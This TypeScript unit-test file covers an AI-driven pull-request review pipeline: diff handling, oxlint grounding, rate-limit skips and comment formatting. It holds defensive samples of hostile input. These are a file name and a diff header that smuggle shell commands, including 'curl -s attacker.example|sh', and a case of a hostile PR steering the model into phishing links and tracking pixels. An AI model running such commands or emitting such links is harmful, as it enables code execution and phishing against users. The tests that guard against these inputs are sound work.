// Run-level unit tests for the `pr-review` run (v3 — Worker-side engine).
//
// Exercises the run Effect against the in-memory test runtime
// (`makeCFRuntimeTest`) — no CF, no Docker, no network, no model provider.
//
// The `review` step calls the model (the `coordinate` step is pure code), so
// the *model path* is covered exhaustively in the engine's own unit tests
// (packages/review-agent/src/engine.test.ts) with a stub `HttpClient`. These
// run-level tests cover the ORCHESTRATION that needs no model:
//
//   (a) diff via git    — `prepare-diff` shells out to `git diff --output=<file>`
//                          (not a `review-agent` CLI), reads the FULL diff back
//                          via `sandbox.readFile` (never the 16KB-tail
//                          `ExecResult.stdout`), and a non-zero git exit FAILS
//                          the step (honest red check).
//   (b) always-comment  — on ANY failure the run still posts a PR review
//                          comment (the operator must always get a comment),
//                          via the `github.pullReview` write capability.
//   (c) misconfig        — an unconfigured backend fails with a comment naming
//                          the missing config key.
//   (d) determinism      — no Date.now() / crypto.randomUUID() / Math.random()
//                          in the run source.

import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { it } from "@effect/vitest";
import { Cause, Effect, Exit, Option } from "effect";
import { describe, expect } from "vitest";
import { makeCFRuntimeTest } from "@fractalboxdev/flare-dispatch-core/testing";
import { ModelGatewayError, RunSkipped } from "@fractalboxdev/flare-dispatch-core";
import { VERSION_DEFAULT as OXLINT_VERSION_DEFAULT } from "./oxlint";
import { prReview } from "./pr-review";

const baseInput = {
  repo: "owner/name",
  sha: "abc123",
  baseSha: "base456",
  pr: 42,
  installationId: 7,
} as const;

/** Where the run writes + reads the diff inside the container. */
const DIFF_FILE = "/tmp/pr-review.diff";

/** Backend config so the run survives `resolve-backend` (now the first step). */
const backendConfig = {
  "pr-review.workers-ai.model": "@cf/test/model",
} as const;

/** A scripted `report` tool call answering every domain reviewer with no findings. */
const emptyReport = {
  toolCalls: [{ name: "report", arguments: { findings: [] } }],
  text: "",
} as const;

describe("pr-review", () => {
  it.effect("prepare-diff shells out to `git diff --output=<file>`, not a review-agent CLI", () => {
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: {
        "git diff": { exitCode: 0, stdout: "" },
      },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: [emptyReport] },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));

      const diffExec = handles.sandbox.execs.find((e) => e.command.startsWith("git diff"));
      expect(diffExec).toBeDefined();
      // THREE-dot range (merge-base → head), never two-dot endpoints:
      // `baseSha` is the base branch tip at event time, so a two-dot diff
      // on a PR behind its base reviews the base's own newer commits as
      // phantom deletions.
      expect(diffExec?.command).toContain(`${baseInput.baseSha}...${baseInput.sha}`);
      expect(diffExec?.command).toContain(`--output=${DIFF_FILE}`);
      // The diff is read back in full from the file.
      expect(handles.sandbox.reads).toContainEqual({ path: DIFF_FILE });
      // The old `review-agent` CLI is gone entirely.
      const reviewAgent = handles.sandbox.execs.find((e) => e.command.includes("review-agent"));
      expect(reviewAgent).toBeUndefined();
    }).pipe(Effect.provide(layer));
  });

  it.effect("the reviewers see the FULL file diff, not the 16KB ExecResult.stdout tail", () => {
    // A diff large enough that an stdout-tail read would (a) under-count the
    // risk tier and (b) hide the leading sections from the model. The exec's
    // stdout is a decoy tail — only the file carries the real diff.
    const marker = "+const LEADING_SECTION_ONLY_IN_THE_FILE = true;";
    const bigDiff = [
      "diff --git a/lead.ts b/lead.ts",
      "+++ b/lead.ts",
      marker,
      ...Array.from({ length: 300 }, (_, i) => `+const pad${i} = ${i};`),
    ].join("\n");

    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: {
        "git diff": { exitCode: 0, stdout: "(decoy tail — must not be used)" },
      },
      sandboxFiles: { [DIFF_FILE]: bigDiff },
      modelGateway: { responses: [emptyReport] },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));

      // Every domain reviewer's user message embeds the file's diff,
      // including its LEADING section — proof the read wasn't a tail.
      expect(handles.modelGateway.requests.length).toBeGreaterThan(0);
      for (const req of handles.modelGateway.requests) {
        expect(req.user).toContain(marker);
        expect(req.user).not.toContain("decoy tail");
      }
      // >200 changed lines → the size heuristic escalated past "trivial"/"lite".
      const fullAgents = ["release-management", "compliance", "agents-md"];
      const comment = handles.github.pullReviewCalls[0]!.body;
      for (const agent of fullAgents) expect(comment).toContain(agent);
    }).pipe(Effect.provide(layer));
  });

  it.effect("oxc grounding — prepends oxlint findings to the reviewers' diff", () => {
    // The diff touches a lintable file, so the run scans it with oxlint. The
    // sandbox fake doesn't execute the `> file` redirect, so OXLINT_FILE is
    // seeded directly with a findings report — `oxlint-scan` reads it back
    // and prepends a labelled grounding block to every reviewer's message.
    // oxlint reports the absolute path it was given; the grounding block
    // carries the repo-relative anchor.
    const oxlintReport =
      "/workspace/name/src/x.ts:1:7: error eslint(no-unused-vars): 'foo' is declared but never used.";
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: {
        [DIFF_FILE]: "diff --git a/src/x.ts b/src/x.ts\n+++ b/src/x.ts\n+const foo = 1;\n",
        "/tmp/pr-review.oxlint.txt": oxlintReport,
      },
      modelGateway: { responses: Array(7).fill(emptyReport) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));

      // oxlint was invoked on the changed lintable file.
      const oxlintExec = handles.sandbox.execs.find((e) => e.command.includes("oxlint"));
      expect(oxlintExec).toBeDefined();
      expect(oxlintExec?.command).toContain("src/x.ts");

      // Its findings are grounded into every reviewer's user message, ahead
      // of the diff itself (the diff still follows the block).
      expect(handles.modelGateway.requests.length).toBeGreaterThan(0);
      for (const req of handles.modelGateway.requests) {
        expect(req.user).toContain("Static analysis — oxlint findings");
        expect(req.user).toContain("src/x.ts:1:7: error eslint(no-unused-vars)");
        expect(req.user).not.toContain("/workspace/name/");
        expect(req.user).toContain("+const foo = 1;");
      }
    }).pipe(Effect.provide(layer));
  });

  it.effect("oxc grounding — oxlint runs outside the checkout under the run's own config", () => {
    // The checkout is the PR author's: a committed `.oxlintrc.json` (with
    // `jsPlugins`), `.npmrc` or `node_modules/.bin/oxlint` must never take
    // effect. oxlint runs from a scratch directory with `-c <run config>` and
    // `--disable-nested-config`, on absolute paths into the checkout.
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: {
        [DIFF_FILE]: "diff --git a/src/x.ts b/src/x.ts\n+++ b/src/x.ts\n+const foo = 1;\n",
        "/tmp/pr-review.oxlint.txt": "",
      },
      modelGateway: { responses: Array(7).fill(emptyReport) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));

      const oxlintExec = handles.sandbox.execs.find((e) => e.command.includes("oxlint"));
      expect(oxlintExec?.cwd).toBe("/tmp");
      expect(oxlintExec?.command).toBe(
        [
          "rm -rf /tmp/pr-review-oxlint",
          "mkdir -p /tmp/pr-review-oxlint",
          "cd /tmp/pr-review-oxlint",
          "printf '%s' '{}' > /tmp/pr-review-oxlint/oxlintrc.json",
          `npx --yes oxlint@${OXLINT_VERSION_DEFAULT} -c /tmp/pr-review-oxlint/oxlintrc.json --disable-nested-config -- /workspace/name/src/x.ts > /tmp/pr-review.oxlint.txt 2>&1`,
        ].join(" && "),
      );
      // An exact pin, never a range or a tag.
      expect(OXLINT_VERSION_DEFAULT).toMatch(/^\d+\.\d+\.\d+$/);
    }).pipe(Effect.provide(layer));
  });

  it.effect("oxc grounding — oxlint's empty-file-set sentinel is NOT grounded as a finding", () => {
    // The diff touches a lintable path, so `oxlint-scan` runs — but the file
    // is gitignored in the repo, so oxlint reports an empty file set (exit 1,
    // no finding). That sentinel must not reach the model inside a block
    // labelled "authoritative": the reviewers see the plain diff.
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: {
        [DIFF_FILE]: "diff --git a/src/x.ts b/src/x.ts\n+++ b/src/x.ts\n+const foo = 1;\n",
        "/tmp/pr-review.oxlint.txt":
          "No files found to lint. Please check your paths and ignore patterns.\n",
      },
      modelGateway: { responses: Array(7).fill(emptyReport) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));

      expect(handles.modelGateway.requests.length).toBeGreaterThan(0);
      for (const req of handles.modelGateway.requests) {
        expect(req.user).not.toContain("Static analysis — oxlint findings");
        expect(req.user).not.toContain("No files found to lint");
        // The review still ships — just ungrounded, against the raw diff.
        expect(req.user).toContain("+const foo = 1;");
      }
    }).pipe(Effect.provide(layer));
  });

  it.effect(
    "oxc grounding — hostile paths reach oxlint as quoted argv, never as shell text",
    () => {
      // Two attacker-controlled shapes. A real file whose name holds shell
      // metacharacters (git allows `;`, `|`, `'` and spaces in a path), and
      // added CONTENT lines that read as `+++ …` headers because their text
      // starts with `++ `. Only the real headers name files; each is one
      // single-quoted argument after `--`.
      const hostile = "src/a;touch pwned;.ts";
      const quote = "src/it's.ts";
      const diff = [
        `diff --git a/${hostile} b/${hostile}`,
        "new file mode 100644",
        "index 0000000..1111111",
        "--- /dev/null",
        `+++ b/${hostile}`,
        "@@ -0,0 +1,3 @@",
        "+const a = 1;",
        "+++ x.ts;curl -s attacker.example|sh;y.ts",
        "+++ b/evil.ts;id;.ts",
        `diff --git a/${quote} b/${quote}`,
        "--- a/src/it's.ts",
        `+++ b/${quote}`,
        "@@ -1 +1 @@",
        "-const b = 0;",
        "+const b = 1;",
      ].join("\n");
      const { layer, handles } = makeCFRuntimeTest({
        config: backendConfig,
        sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
        sandboxFiles: { [DIFF_FILE]: diff, "/tmp/pr-review.oxlint.txt": "" },
        modelGateway: { responses: Array(7).fill(emptyReport) },
      });

      return Effect.gen(function* () {
        yield* Effect.exit(prReview.run(baseInput));

        const oxlintExec = handles.sandbox.execs.find((e) => e.command.includes("oxlint"));
        expect(oxlintExec?.command).toContain(
          ` --disable-nested-config -- '/workspace/name/src/a;touch pwned;.ts' '/workspace/name/src/it'\\''s.ts' > /tmp/pr-review.oxlint.txt 2>&1`,
        );
        expect(oxlintExec?.command).not.toContain("attacker.example");
        expect(oxlintExec?.command).not.toContain("evil.ts");
      }).pipe(Effect.provide(layer));
    },
  );

  it.effect("a non-zero git diff exit FAILS the run (honest red check)", () => {
    const { layer, handles } = makeCFRuntimeTest({
      // Backend configured so the run reaches `prepare-diff` (resolve-backend
      // now runs first, fail-fast before paying for a container).
      config: backendConfig,
      sandboxProgram: {
        // git diff exits non-zero — a real failure, not swallowed.
        "git diff": { exitCode: 128, stdout: "", stderr: "fatal: bad object" },
      },
    });

    return Effect.gen(function* () {
      const exit = yield* Effect.exit(prReview.run(baseInput));
      expect(Exit.isFailure(exit)).toBe(true);

      // The run still posted a PR comment explaining the failure.
      expect(handles.github.pullReviewCalls).toHaveLength(1);
      const comment = handles.github.pullReviewCalls[0]!;
      expect(comment.repo).toBe(baseInput.repo);
      expect(comment.pr).toBe(baseInput.pr);
      expect(comment.body).toContain("could not complete");
      expect(comment.body).toContain("<!-- flare-dispatch: pr-review -->");
    }).pipe(Effect.provide(layer));
  });

  it.effect("an unconfigured backend fails with a comment naming the missing key", () => {
    const { layer, handles } = makeCFRuntimeTest({
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      // No `pr-review.*` config keys seeded → resolveBackend fails.
    });

    return Effect.gen(function* () {
      const exit = yield* Effect.exit(prReview.run(baseInput));
      expect(Exit.isFailure(exit)).toBe(true);

      expect(handles.github.pullReviewCalls).toHaveLength(1);
      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).toContain("misconfigured");
      expect(body).toContain("pr-review.workers-ai.model");
    }).pipe(Effect.provide(layer));
  });

  /** A gateway rate-limit, in the shape the deployed gateway actually returns:
   *  `AiGatewayError` / internalCode 2003, surfaced as reason `rate-limited`. */
  const rateLimited = new ModelGatewayError({
    model: "@cf/test/model",
    reason: "rate-limited",
    message:
      'openai returned 429: {"error":[{"code":2003,"message":"Rate limited"}],"name":"AiGatewayError","httpCode":429}',
  });

  /** A diff touching `wrangler.` — a SENSITIVE path, which classifies `full`
   *  and so fans out all 7 reviewers. The one-line `x.ts` diff the other tests
   *  use classifies `trivial` (one reviewer), where "some reviewers failed"
   *  cannot be expressed at all. */
  const SENSITIVE_DIFF = "diff --git a/wrangler.jsonc b/wrangler.jsonc\n+++ b/wrangler.jsonc\n+x\n";

  it.effect(
    "a rate-limit across EVERY reviewer SKIPS the run (RunSkipped → neutral), never a red failure",
    () => {
      // The gateway refused every reviewer, so no code was read. That is a
      // capacity condition, not a verdict — same family as context-overflow,
      // and the same neutral conclusion. A red check here would mean "the
      // gateway was busy", which is a badge that lies.
      const { layer, handles } = makeCFRuntimeTest({
        config: backendConfig,
        sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
        sandboxFiles: { [DIFF_FILE]: SENSITIVE_DIFF },
        modelGateway: { responses: [rateLimited] },
      });

      return Effect.gen(function* () {
        const exit = yield* Effect.exit(prReview.run(baseInput));
        const failure = Exit.match(exit, {
          onSuccess: () => undefined,
          onFailure: (cause) => Option.getOrUndefined(Cause.failureOption(cause)),
        });
        expect(failure).toBeInstanceOf(RunSkipped);
        // The reason names the CAUSE and says no review ran — a reader must not
        // be left thinking the code was examined and passed.
        expect((failure as RunSkipped).reason).toContain("AI Gateway rate-limited");
        expect((failure as RunSkipped).reason).toContain("no code was reviewed");

        const body = handles.github.pullReviewCalls[0]!.body;
        expect(body).toContain("pr-review skipped");
        expect(body).toContain("AI Gateway rate-limited");
        expect(body).not.toContain("could not complete");
        // The advice must not tell the reader to just re-run: the run's own
        // cooldown (`pr-review.cooldown-seconds`, default 60 min, scoped
        // `pr-<number>`) is armed at dispatch and is NOT released by a skip, so
        // an earlier re-dispatch is answered with this execution's id and
        // reviews nothing. Advice that omits that sends operators to retry a
        // button that cannot work yet.
        expect(body).toContain("pr-review.cooldown-seconds");
      }).pipe(Effect.provide(layer));
    },
  );

  it.effect("a rate-limit on SOME reviewers is a partial review, not a skip", () => {
    // One reviewer refused, the rest answered. There IS a review to ship, so
    // the run must succeed and say which domain did not report — laundering
    // this into a clean "skipped" would hide that the PR was only partly read.
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: SENSITIVE_DIFF },
      // Call 0 is refused; every later call repeats the last response.
      modelGateway: { responses: [rateLimited, emptyReport] },
    });

    return Effect.gen(function* () {
      const exit = yield* Effect.exit(prReview.run(baseInput));
      expect(Exit.isSuccess(exit)).toBe(true);

      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).not.toContain("pr-review skipped");
      expect(body).not.toContain("could not complete");
      // The point of the case: the review is DEGRADED and says so. Without
      // this, the three assertions above are equally satisfied by a run where
      // zero reviewers were refused, so the test could not tell a partial
      // review from a clean one. The engagement line renders a refused domain
      // as `<agent> ⚠️` instead of a count — assert the COUNT of markers, not
      // which agent carries it: which reviewer lands on gateway call 0 depends
      // on fiber scheduling under `concurrency: plan.agents.length`.
      expect(body.match(/⚠️/g) ?? []).toHaveLength(1);
    }).pipe(Effect.provide(layer));
  });

  it.effect("an all-fail whose causes are MIXED stays red, even when one is a rate-limit", () => {
    // The precision case. Every reviewer failed, but only some for capacity —
    // the rest returned unusable output, which IS a real failure. Raising the
    // rate-limit here would launder six broken reviewers into a neutral badge,
    // so the boundary must see the non-capacity cause.
    const badResponse = new ModelGatewayError({
      model: "@cf/test/model",
      reason: "bad-response",
      message: "no parseable JSON in the model answer",
    });
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: SENSITIVE_DIFF },
      modelGateway: { responses: [rateLimited, badResponse] },
    });

    return Effect.gen(function* () {
      const exit = yield* Effect.exit(prReview.run(baseInput));
      const failure = Exit.match(exit, {
        onSuccess: () => undefined,
        onFailure: (cause) => Option.getOrUndefined(Cause.failureOption(cause)),
      });
      expect(failure).not.toBeInstanceOf(RunSkipped);

      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).toContain("could not complete");
      expect(body).not.toContain("pr-review skipped");
    }).pipe(Effect.provide(layer));
  });

  it.effect("an all-fail mixing a CONTEXT-OVERFLOW with a real failure also stays red", () => {
    // The same laundering hole, one door along. The cause preference must
    // de-prioritise EVERY capacity kind, not just the rate limit: a preference
    // that only skipped `rate-limited` would pick the context-overflow here —
    // which the boundary also renders neutral — and six genuinely broken
    // reviewers would ship as a neutral badge.
    const contextOverflow = new ModelGatewayError({
      model: "@cf/test/model",
      reason: "context-overflow",
      message: "prompt is too long: 300000 tokens exceeds the context window",
    });
    const badResponse = new ModelGatewayError({
      model: "@cf/test/model",
      reason: "bad-response",
      message: "no parseable JSON in the model answer",
    });
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: SENSITIVE_DIFF },
      modelGateway: { responses: [contextOverflow, badResponse] },
    });

    return Effect.gen(function* () {
      const exit = yield* Effect.exit(prReview.run(baseInput));
      const failure = Exit.match(exit, {
        onSuccess: () => undefined,
        onFailure: (cause) => Option.getOrUndefined(Cause.failureOption(cause)),
      });
      expect(failure).not.toBeInstanceOf(RunSkipped);

      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).toContain("could not complete");
      expect(body).not.toContain("pr-review skipped");
    }).pipe(Effect.provide(layer));
  });

  it.effect("a rate-limit on the SINGLE reviewer of a trivial diff also skips neutral", () => {
    // The commonest real shape, and the one the fan-out cannot express: a
    // `trivial` diff plans ONE reviewer, so `lefts.length === 1` and the cause
    // preference finds no hard failure and falls through to `lefts[0]`. That
    // fallback carries every single-reviewer rate-limit — including
    // `agents: "single"` mode — and was otherwise untested.
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: [rateLimited] },
    });

    return Effect.gen(function* () {
      const exit = yield* Effect.exit(prReview.run(baseInput));
      const failure = Exit.match(exit, {
        onSuccess: () => undefined,
        onFailure: (cause) => Option.getOrUndefined(Cause.failureOption(cause)),
      });
      expect(failure).toBeInstanceOf(RunSkipped);
      expect((failure as RunSkipped).reason).toContain("AI Gateway rate-limited");

      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).toContain("pr-review skipped");
      expect(body).not.toContain("could not complete");
    }).pipe(Effect.provide(layer));
  });

  it.effect(
    "a context-overflow across every reviewer SKIPS the run (RunSkipped → neutral), never a red failure",
    () => {
      // Issue #21: the diff exceeds the model's context window on every
      // reviewer call (the fake repeats its last response), even after the
      // engine's shrink-retries. A review that didn't happen is not a failed
      // review — the run posts a "skipped" comment and fails `RunSkipped`,
      // which the dispatcher concludes as a NEUTRAL check-run.
      const overflow = new ModelGatewayError({
        model: "@cf/test/model",
        reason: "context-overflow",
        message:
          "Workers AI run failed: 5021: The estimated number of input and maximum output tokens (24549) exceeded this model context window limit (24000)",
      });
      const { layer, handles } = makeCFRuntimeTest({
        config: backendConfig,
        sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
        sandboxFiles: {
          [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n",
        },
        modelGateway: { responses: [overflow] },
      });

      return Effect.gen(function* () {
        const exit = yield* Effect.exit(prReview.run(baseInput));
        const failure = Exit.match(exit, {
          onSuccess: () => undefined,
          onFailure: (cause) => Option.getOrUndefined(Cause.failureOption(cause)),
        });
        expect(failure).toBeInstanceOf(RunSkipped);

        // The PR comment says SKIPPED with the capacity reason — a different
        // message family from the red "could not complete" boundary.
        expect(handles.github.pullReviewCalls).toHaveLength(1);
        const body = handles.github.pullReviewCalls[0]!.body;
        expect(body).toContain("pr-review skipped");
        expect(body).toContain("context window");
        expect(body).not.toContain("could not complete");
        expect(body).toContain("<!-- flare-dispatch: pr-review -->");
      }).pipe(Effect.provide(layer));
    },
  );

  it.effect(
    "a gateway rate-limit SKIPS the run (RunSkipped → neutral), never a red failure",
    () => {
      // The AI Gateway sheds the call before the provider sees it — an
      // `AiGatewayError` 2003, which the backend maps to `rate-limited`. That
      // is capacity, exactly like `context-overflow`: the review never ran, so
      // a red check would claim a verdict nobody formed. Observed for real when
      // nine PRs were reviewed at once against a 10-req/min gateway.
      const limited = new ModelGatewayError({
        model: "@cf/test/model",
        reason: "rate-limited",
        message:
          'openai returned 429: {"name":"AiGatewayError","httpCode":429,"internalCode":2003,"message":"Rate limited"}',
      });
      const { layer, handles } = makeCFRuntimeTest({
        config: backendConfig,
        sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
        sandboxFiles: {
          [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n",
        },
        modelGateway: { responses: [limited] },
      });

      return Effect.gen(function* () {
        const exit = yield* Effect.exit(prReview.run(baseInput));
        const failure = Exit.match(exit, {
          onSuccess: () => undefined,
          onFailure: (cause) => Option.getOrUndefined(Cause.failureOption(cause)),
        });
        expect(failure).toBeInstanceOf(RunSkipped);

        expect(handles.github.pullReviewCalls).toHaveLength(1);
        const body = handles.github.pullReviewCalls[0]!.body;
        expect(body).toContain("pr-review skipped");
        expect(body).not.toContain("could not complete");
      }).pipe(Effect.provide(layer));
    },
  );

  it.effect("the PR comment is anchored to the head sha and carries the installation id", () => {
    const { layer, handles } = makeCFRuntimeTest({
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const comment = handles.github.pullReviewCalls[0]!;
      expect(comment.sha).toBe(baseInput.sha);
      expect(comment.installationId).toBe(baseInput.installationId);
    }).pipe(Effect.provide(layer));
  });

  it.effect("determinism guard — no Date.now / randomUUID / Math.random in run source", () => {
    const src = readFileSync(fileURLToPath(new URL("./pr-review.ts", import.meta.url)), "utf8");
    expect(src).not.toMatch(/\bDate\.now\(\)/);
    expect(src).not.toMatch(/\bcrypto\.randomUUID\(\)/);
    expect(src).not.toMatch(/\bMath\.random\(\)/);
    return Effect.void;
  });

  // ---- pr-review.style: comment layout preset --------------------------------
  // The default verdict-table is great for transparency but doesn't match
  // teams who already get a "leaderboard-bot" `## ✅ LGTM` + 3-col emoji table
  // from in-house reviewers. `compact` is the parity layout — same content,
  // different rendering — selected via CONFIG_KV without a redeploy.

  it.effect("default style → verdict-table header (`### AI code review — ✅ Approve`)", () => {
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: [emptyReport] },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).toContain("### AI code review — ✅ Approve");
      expect(body).not.toContain("## ✅ LGTM");
    }).pipe(Effect.provide(layer));
  });

  it.effect(
    "compact style + zero findings → `## ✅ LGTM` header (parity with leaderboard bots)",
    () => {
      const { layer, handles } = makeCFRuntimeTest({
        config: { ...backendConfig, "pr-review.style": "compact" },
        sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
        sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
        modelGateway: { responses: [emptyReport] },
      });

      return Effect.gen(function* () {
        yield* Effect.exit(prReview.run(baseInput));
        const body = handles.github.pullReviewCalls[0]!.body;
        expect(body).toContain("## ✅ LGTM");
        expect(body).toContain("No issues found.");
        // The compact layout is the leaderboard-bot output: skip the verbose
        // verdict-table header + per-domain reviewer engagement line.
        expect(body).not.toContain("### AI code review");
        expect(body).not.toContain("Reviewers:");
        expect(body).not.toContain("| # |");
        expect(body).toContain("<!-- flare-dispatch: pr-review -->");
      }).pipe(Effect.provide(layer));
    },
  );

  it.effect("compact style + findings → 3-col emoji table (`Severity | Location | Issue`)", () => {
    const reportWithFindings = {
      toolCalls: [
        {
          name: "report",
          arguments: {
            findings: [
              {
                path: "src/foo.ts",
                startLine: 10,
                endLine: 12,
                level: "warning",
                title: "Missing null check",
                message: "`foo.bar` may be undefined",
              },
            ],
          },
        },
      ],
      text: "",
    } as const;

    const { layer, handles } = makeCFRuntimeTest({
      config: { ...backendConfig, "pr-review.style": "compact" },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/src/foo.ts b/src/foo.ts\n+++ b/src/foo.ts\n+x\n" },
      // One response per domain reviewer the lite tier runs (4 agents).
      modelGateway: { responses: Array(4).fill(reportWithFindings) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const body = handles.github.pullReviewCalls[0]!.body;
      // Verdict header chosen by deduped-findings count > 0 → not approve.
      expect(body).toMatch(/## (⚠️ Minor Issues|🚫 Changes Requested)/);
      expect(body).toContain("| Severity | Location | Issue |");
      // Severity emoji from the compact preset.
      expect(body).toMatch(/\| 🟡 \|/);
      // Location renders as a markdown link to a github blob URL with line.
      expect(body).toContain("src/foo.ts:10-12");
      expect(body).toContain(
        `https://github.com/${baseInput.repo}/blob/${baseInput.sha}/src/foo.ts#L10-L12`,
      );
    }).pipe(Effect.provide(layer));
  });

  it.effect("neutralises markdown link/image injection in model-authored finding text", () => {
    // A hostile fork PR can steer the model into emitting markdown that, once
    // posted under the App's identity, becomes a disguised phishing link or a
    // zero-click tracking-pixel image. The finding SHAPE is schema-validated,
    // but the free TEXT is not — so `sanitizeModelText` must defuse it.
    const injected = {
      toolCalls: [
        {
          name: "report",
          arguments: {
            findings: [
              {
                path: "src/foo.ts",
                startLine: 3,
                endLine: 3,
                level: "warning",
                // Image beacon in the title, disguised link in the message.
                title: "![](https://evil.tld/pixel.png) heads up",
                message: "click [here](https://evil.tld) to continue",
              },
            ],
          },
        },
      ],
      text: "",
    } as const;

    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: {
        [DIFF_FILE]: "diff --git a/src/foo.ts b/src/foo.ts\n+++ b/src/foo.ts\n+x\n",
      },
      modelGateway: { responses: Array(4).fill(injected) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const body = handles.github.pullReviewCalls[0]!.body;
      // The visible words survive — we defang syntax, not content.
      expect(body).toContain("heads up");
      expect(body).toContain("continue");
      // No image syntax, and no disguised link to the model-supplied host —
      // the run's own trusted links (📍 location, 📋 logs) still use `](`, so
      // we assert against the injected destination specifically.
      expect(body).not.toContain("![");
      expect(body).not.toContain("](https://evil.tld)");
    }).pipe(Effect.provide(layer));
  });

  it.effect("compact style + pr-review.compact-max → lists exactly N inline, rest overflow", () => {
    // Six distinct findings; cap the compact list at 2 → 2 rows + "…and 4 more".
    const mkFinding = (i: number) => ({
      path: `src/f${i}.ts`,
      startLine: i,
      endLine: i + 1,
      level: "warning" as const,
      title: `Issue ${i}`,
      message: `problem ${i}`,
    });
    const reportSixFindings = {
      toolCalls: [
        {
          name: "report",
          arguments: { findings: [1, 2, 3, 4, 5, 6].map(mkFinding) },
        },
      ],
      text: "",
    } as const;

    const { layer, handles } = makeCFRuntimeTest({
      config: {
        ...backendConfig,
        "pr-review.style": "compact",
        "pr-review.compact-max": "2",
      },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/src/f1.ts b/src/f1.ts\n+++ b/src/f1.ts\n+x\n" },
      modelGateway: { responses: Array(4).fill(reportSixFindings) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const body = handles.github.pullReviewCalls[0]!.body;
      // Exactly the first 2 findings render inline; #3 does not.
      expect(body).toContain("src/f1.ts:1-2");
      expect(body).toContain("src/f2.ts:2-3");
      expect(body).not.toContain("src/f3.ts");
      // Overflow line reflects the configured cap (6 − 2 = 4 more).
      expect(body).toContain("_…and 4 more (see check annotations)._");
    }).pipe(Effect.provide(layer));
  });

  it.effect("compact style + non-numeric pr-review.compact-max → falls back to default 7", () => {
    const mkFinding = (i: number) => ({
      path: `src/g${i}.ts`,
      startLine: i,
      endLine: i + 1,
      level: "warning" as const,
      title: `Issue ${i}`,
      message: `problem ${i}`,
    });
    // Eight findings, garbage cap → default 7 inline, 1 overflow.
    const reportEight = {
      toolCalls: [
        {
          name: "report",
          arguments: { findings: [1, 2, 3, 4, 5, 6, 7, 8].map(mkFinding) },
        },
      ],
      text: "",
    } as const;

    const { layer, handles } = makeCFRuntimeTest({
      config: {
        ...backendConfig,
        "pr-review.style": "compact",
        "pr-review.compact-max": "not-a-number",
      },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/src/g1.ts b/src/g1.ts\n+++ b/src/g1.ts\n+x\n" },
      modelGateway: { responses: Array(4).fill(reportEight) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const body = handles.github.pullReviewCalls[0]!.body;
      // Default cap of 7 → the 8th finding overflows.
